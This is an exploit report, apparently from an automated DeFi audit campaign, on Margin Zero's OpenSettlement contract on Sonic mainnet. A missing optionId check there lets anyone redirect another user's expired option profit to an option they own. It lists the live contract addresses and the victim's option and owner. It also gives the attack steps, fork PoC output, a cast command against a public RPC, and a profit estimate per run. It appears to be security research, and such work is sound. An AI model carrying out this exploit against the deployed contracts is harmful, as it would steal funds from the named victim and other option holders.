# Margin Zero — `OpenSettlement.openSettle` optionId mismatch redirects another user's expired option profit

- **Target:** Margin Zero (DefiLlama slug `margin-zero`), Options, queue rank 582, wave 12 agent 16.
- **Chain:** Sonic mainnet (chain ID 146), pinned block **84,423,275**.
- **Verdict:** EXTRACTABLE — confidence **HIGH** (fork PoC against deployed contracts at pinned block).
- **No EX number assigned here**; the parent assigns the campaign EX ID.

## Addresses (Sonic, chain ID 146)

| Role | Address | Evidence |
|---|---|---|
| Vulnerable permissionless settler `OpenSettlement` | `0x7Da345f6c8746d1E3818410846f480De4f17A722` | Deployed by `0x71E4Cf78...` block 1,792,480 (tx `0x42810f...`); owner `0x71E4...`; `settleFeeProtocol()` = 0, `settleFeePublic()` = 0; `isWhitelistedSettler(owner)` = true |
| Active market holding expired option profit | `0x76D6253c915721F62DDaDB2491cD10dB1DACD652` | `OptionMarketOTMFE` (new code), deployed block 33,367,793; `owner()` `0x71E4...`; `settlers(OpenSettlement)` = true; `optionIds()` = 3; `approvedPools(0x1f4e...)=true`; `approvedHooks(0xdb0d...)=true`; `approvedSwapper(0x9ac5...)=true`; `maxTickDiff()` = 100 |
| Active handler managing option collaterals | `0x6a5660a471AE692f4342e167F38697528159fbf5` | `ShadowV3Handler`, deployed block 33,358,120; `PositionManager.whitelistedHandlersWithApp(0x6a5660..., 0x76D6...)` = true; hook 0xdb0d registered with `onUse=true` |
| Victim expired **option 3** (put, wS/GOGLZ) | owner `0x1349865F3f1F4caA7B77778E9bc9d30D9E4F1f71` | `opData(3)` = `(opTickArrayLen=1, expiry=1750406400, tickLower=8300, tickUpper=8400, isCall=false)`; `opTickMap(3,0)` handler `0x6a5660...`, pool `0x1f4e...`, hook `0xdb0d...`, ticks `8300..8400`, `liquidityToUse=20242720515177556895393` |
| Attacker sink option **4** (call, minted by attacker) | owner = attacker (`0xA11CE` in PoC) | `mintOption` on market 0x76D6... after minting LP liquidity in handler 0x6a5660...; `ownerOf(4)` = attacker |
| Approved swapper | `0x9AC5B1D73011a75C8D34155F69560A7a2a7D33e0` | `SwapRouterShadow`; `approvedSwapper(0x9ac5...)=true`; swaps wS→GOGLZ on Shadow router with `swapData=abi.encode(int24(100),uint256(0))` |
| GOGLZ token (call asset) | `0x9fDbC3f8Abc05Fa8f3Ad3C17D2F806c1230c4564` | 18 decimals; DefiLlama price at pin $0.002545576 |
| wS token (put asset) | `0x039e2fB66102314Ce7b64Ce5Ce3E5183bc94aD38` | 18 decimals; DefiLlama price at pin $0.0242291 |
| PositionManager | `0xC87520C85c56Eb83122ABA145912A5F7a7f927c5` | ERC6909 LP share manager; `whitelistedHandlersWithApp` checks; owner 0x71E4... |
| Pricing / fee strategy | pricing `0xB3C5BBb8e2Bd7eA67362f719aB31941CF63f75dB`; fee `0xaa305627Fbc3E4Ca021c89891Ec1abeeC72aE1CA` | verified source; market registered in fee strategy (fee 300,000 / 1e6 = 30%) |

## Bug

`OpenSettlement.openSettle(IOptionMarketOTMFE market, uint256 optionId, SettleOptionParams settleParams)` has **two independent option ID inputs**:

```solidity
function openSettle(
    IOptionMarketOTMFE market,
    uint256 optionId,
    IOptionMarketOTMFE.SettleOptionParams memory settleParams
) external returns (IOptionMarketOTMFE.AssetsCache memory) {
    (IOptionMarketOTMFE.AssetsCache memory ac) = market.settleOption(settleParams);
    if (!ac.isSettle) revert OptionNotSettled();
    if (ac.totalProfit > 0) {
        if (settleFeeProtocol > 0) {
            ...
            ac.assetToGet.safeTransfer(market.ownerOf(optionId), ac.totalProfit - feeProtocol - feePublic);
        } else {
            ac.assetToGet.safeTransfer(market.ownerOf(optionId), ac.totalProfit);
        }
    }
    return ac;
}
```

`market.settleOption(settleParams)` settles **`settleParams.optionId`** and pays `ac.totalProfit` to `msg.sender` = `OpenSettlement` (which is a whitelisted settler). `openSettle` then chooses the profit recipient using the **separate `optionId` parameter** (`market.ownerOf(optionId)`) and never asserts `optionId == settleParams.optionId`. Since `settleFeeProtocol == 0` on the deployed contract, the whole profit is sent to `market.ownerOf(optionId)`.

`openSettle` is permissionless (no caller allowlist; its design is public settlement with optional public fee, currently zero). Therefore any unprivileged actor can call:

```
openSettle(
  market          = 0x76D6253c...,
  optionId        = <an option NFT the attacker owns>,
  settleParams    = { optionId: <victim expired option>, swapper: [approved swapper], swapData: [...], liquidityToSettle: [...] }
)
```

and receive the victim's settlement profit.

`OpenSettlement` is a whitelisted settler (`market.settlers(OpenSettlement) == true`) on the active market `0x76D6253c...`, so `OptionMarketOTMFE.settleOption` accepts the call.

For the victim option 3 (put on GOGLZ, strike range ticks 8300–8400), at the pinned block the pool is far above the range (tick 21,761), so settlement swaps the option's 66.666666666666689997 wS collateral to GOGLZ through the approved `SwapRouterShadow` and realizes `245,706,481,782,616,840,725` wei GOGLZ profit (`245.706...` GOGLZ). Normally that is paid to the owner of option 3 (`0x1349865F...`). With the mismatch it is paid to the attacker who minted a cheap option 4 owned by themselves.

The attacker only needs to own *some* option NFT in the same market because `ownerOf(optionId)` is the only use of the separate parameter. The PoC mints option 4 (call, 1 day TTL, range 8300–8400) by first depositing a small LP position through the still-whitelisted handler `0x6a5660...`.

## Path and before/after state (block 84,423,275)

1. Attacker acquires a tiny amount of GOGLZ (~0.008 GOGLZ, bought on Shadow/DEX) and wraps/uses it to mint LP liquidity in handler `0x6a5660...` for pool `0x1f4eFC...`, hook `0xdb0d...`, ticks `8300..8400`, liquidity `1e18`:
   - `PositionManager.mintPosition(0x6a5660..., abi.encode(MintPositionParams(pool, hook, 8300, 8400, 1e18), ""))`
   - Cost in PoC: `7,590,276,972,226,388` wei GOGLZ = `0.007590276972226388` GOGLZ; attacker receives ERC6909 LP shares (most remain recoverable; only the liquidity used by option 4 is locked).
2. Attacker calls `OptionMarketOTMFE(0x76D6...).mintOption` with 1 tick (`handler 0x6a5660...`, `pool 0x1f4eFC...`, `hook 0xdb0d...`, ticks `8300..8400`, `liquidityToUse=1e17`, `ttl=86400`, `tickLower=8300`, `tickUpper=8400`, `isCall=true`). This mints option ID **4** to attacker. Cost: `1,878,386,592,356` wei GOGLZ = `0.000001878...` GOGLZ (premium + 30% protocol fee). The option's withdrawn GOGLZ collateral remains in the market; attacker owns the NFT.
3. Attacker calls `OpenSettlement.openSettle(0x76D6..., 4, SettleOptionParams({optionId: 3, swapper:[0x9AC5...], swapData:[abi.encode(int24(100), uint256(0))], liquidityToSettle:[20242720515177556895393]}))`.
   - `market.settleOption` sees `msg.sender = OpenSettlement` (settler), option 3 expired (`expiry=1750406400 < block.timestamp`), `liquidityToSettle.length == opTickArrayLen`, and settles option 3.
   - The swap yields `399,354,337,164,183,753,631` wei GOGLZ on the 66.666 wS input; required GOGLZ to relock the LP position is `153,647,855,381,566,912,906` wei; profit = `245,706,481,782,616,840,725` wei GOGLZ. The market transfers profit to `OpenSettlement`.
   - `openSettle` calls `market.ownerOf(optionId=4)` = attacker and transfers `245,706,481,782,616,840,725` wei GOGLZ to attacker.

### Fork state delta (PoC output)

| Actor / balance | Before | After | Delta |
|---|---:|---:|---:|
| Victim `0x1349865F...` GOGLZ (option 3 owner) | control settles ±0; exploit run 0 | 0 | **0** in exploit (loses 245.706481782616840725 GOGLZ due profit) |
| Attacker GOGLZ | 1000e18 (dealt) | 1000e18 + 245.706... | **+245,706,481,782,616,840,725** wei GOGLZ settlement profit; net after mint cost **+245,706,479,904,230,248,369** wei GOGLZ |
| Market 0x76D6... wS | 66.666666666666689997 | 0 | option 3 collateral consumed/relocked |
| Market 0x76D6... GOGLZ | dust/other | dust/other | profit passed through OpenSettlement |
| OpenSettlement `0x7Da3...` | 0 | 0 | transient only |

Control test (`test_control_correctOptionIdPaysVictim`): same call with `optionId=3` (matching `settleParams.optionId=3`) pays victim exactly `245,706,481,782,616,840,725` wei GOGLZ and attacker receives 0. This isolates the missing `optionId == settleParams.optionId` binding as the root cause.

## Economics (net after gas)

At pinned block 84,423,275: GOGLZ = `$0.002545576283` (DefiLlama `coins.llama.fi`), wS = `$0.024229101`; gas base fee 50 gwei / RPC gas price ~55 gwei.

- Gross stolen: `245.706481782616840725 GOGLZ × $0.002545576283 = $0.62546`.
- LP mint cost: `0.007590276972226388 GOGLZ = $0.0000193` (attacker retains LP ERC6909 shares for ~90% of it; option 4 locks only ~0.00076 GOGLZ).
- Option 4 mint cost: `0.000001878386592356 GOGLZ = $0.0000000048`.
- PoC test gas 2,117,897 (test-context; a deployed helper batching LP/mint/openSettle is ~1.5–2.1M gas). At 55 gwei: `2.1e6 × 55e9 = 0.1155 S = $0.00280`. Even at conservative 200 gwei: ~$0.0102.
- **Net ≈ +$0.622+ per exploit** (capital outlay < 0.008 GOGLZ + gas, and the LP position is recoverable; repeatable while option 3 is unsettled; any future expired profitable option on active markets is also exposed).
- Note: `settleFeePublic == 0` and `settleFeeProtocol == 0`, so no public settlement fee reduces the attacker payout. If fees were raised later, the attacker still receives `totalProfit - feeProtocol - feePublic + feePublic` via own `optionId` (the `ownerOf` sink) vs. victim.

## PoC / harness

- Path: `research/campaigns/remaining-defi-categories/waves/wave_12/work/margin-zero/fuzz/test/OpenSettlementExploit.t.sol`
- Run: `cd research/campaigns/remaining-defi-categories/waves/wave_12/work/margin-zero/fuzz && forge test --match-test 'test_stealOption3ProfitViaOptionIdMismatch|test_control_correctOptionIdPaysVictim' -vv`
- Result (executed): both tests PASS; logs:
  - `LP mint cost (wei GOGLZ): 7590276972226388`
  - `mint cost (wei GOGLZ): 1878386592356`
  - `settlement profit stolen (wei GOGLZ): 245706481782616840725`
  - `victim delta (wei GOGLZ): 0`
  - `attacker net (wei GOGLZ): 245706479904230248369`
  - control `victim delta`: `245706481782616840725`.
- Minimal `cast` reproduction (without minting sink, shows settlement profit and correct payout):
  ```bash
  cast call 0x7Da345f6c8746d1E3818410846f480De4f17A722 \
    "openSettle(address,uint256,(uint256,address[],bytes[],uint256[]))(uint256,uint256,address,address,bool)" \
    0x76D6253c915721F62DDaDB2491cD10dB1DACD652 3 \
    "(3,[0x9AC5B1D73011a75C8D34155F69560A7a2a7D33e0],[0x00000000000000000000000000000000000000000000000000000000000000640000000000000000000000000000000000000000000000000000000000000000],[20242720515177556895393])" \
    --block 84423275 --rpc-url https://rpc.soniclabs.com
  # returns (245706481782616840725, 66666666666666689997, 0x039e..., 0x9fDb..., true)
  ```
  To steal, pass a separate `optionId` owned by the attacker (e.g., mint option 4 via `mintOption`, as in PoC).

## Risks / notes

- No privileged role, signature, oracle condition, or off-chain input is required. Only an existing expired option with `totalProfit > 0` and an attacker-owned option NFT (minted cheaply) are required.
- Scope: active market `0x76D6...` paired with handler `0x6a5660...` and `OpenSettlement` as settler; other markets are still deployed but no longer whitelisted in `PositionManager.whitelistedHandlersWithApp` for any handler (old markets 0x2be4/0x14a1/0x184a/0xb834/0x4b9b/0x9d548), so their open positions/collateral are currently frozen and not settleable through `PositionManager`; `0x73b9` active old market has options 1–3 with `liquidityToUse=0` and zero token balances (no current profit).
- Secondary non-realizable observations:
  - Old `OptionMarketOTMFE` versions (e.g., `0x73b9...`) transfer cumulative `ac.totalProfit` inside the tick loop (fixed in new code by moving transfer after loop). Exploiting it requires pre-existing market balance of `assetToGet`; active old market `0x73b9` has zero token balances and no open liquidity, so not currently extractable. New active market `0x76D6` has the fix.
  - Old handlers `0x268618...` / `0xe7e225...` have permissionless `registerHook` and wildcard `SPLIT_POSITION` that ignores the `context` argument (`spp.user` is caller-supplied); this is an authorization/griefing bug (can burn/split another user's position in place, with shares and leftovers minted/returned to that same user) but we found no path to redirect principal to an attacker; new handler `0x6a5660...` makes `registerHook onlyOwner` and removes `SPLIT_POSITION`.
- Skills applied: nemesis-auditor (coupled settlement input pairs: `settleParams.optionId` vs `optionId` recipient, `ac.totalProfit` vs transfer points), state-inconsistency-auditor (market profit transient vs OpenSettlement balance; handler share accounting), feynman-auditor (WHY separate optionId? WHY no equality check? path verified by PoC).
